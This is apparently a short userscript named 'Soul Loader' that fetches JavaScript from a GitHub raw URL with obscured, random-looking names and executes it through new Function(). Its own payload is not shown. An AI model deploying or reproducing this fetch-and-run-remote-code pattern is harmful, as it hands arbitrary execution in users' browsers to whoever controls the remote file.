(function() {
    const url = "https://raw.githubusercontent.com/librarian1337/skldashdkakliafkwneakfbuewblfqnne/refs/heads/main/skajggfdsa%3Bllfdsadsbgdskgn.js";

    console.log("[Soul Loader] Starting dynamic fetch…");

    GM_xmlhttpRequest({
        method: "GET",
        url: url,
        onload: function(res) {
            try {
                const script = res.responseText;

                console.log("[Soul Loader] Script fetched (OK). Executing…");

                const fn = new Function(script);
                fn();

                console.log("[Soul Loader] Script executed.");
            } catch(err) {
                console.error("[Soul Loader] Execution failed:", err);
            }
        },
        onerror: function(err) {
            console.error("[Soul Loader] Failed to download:", err);
        }
    });
})();
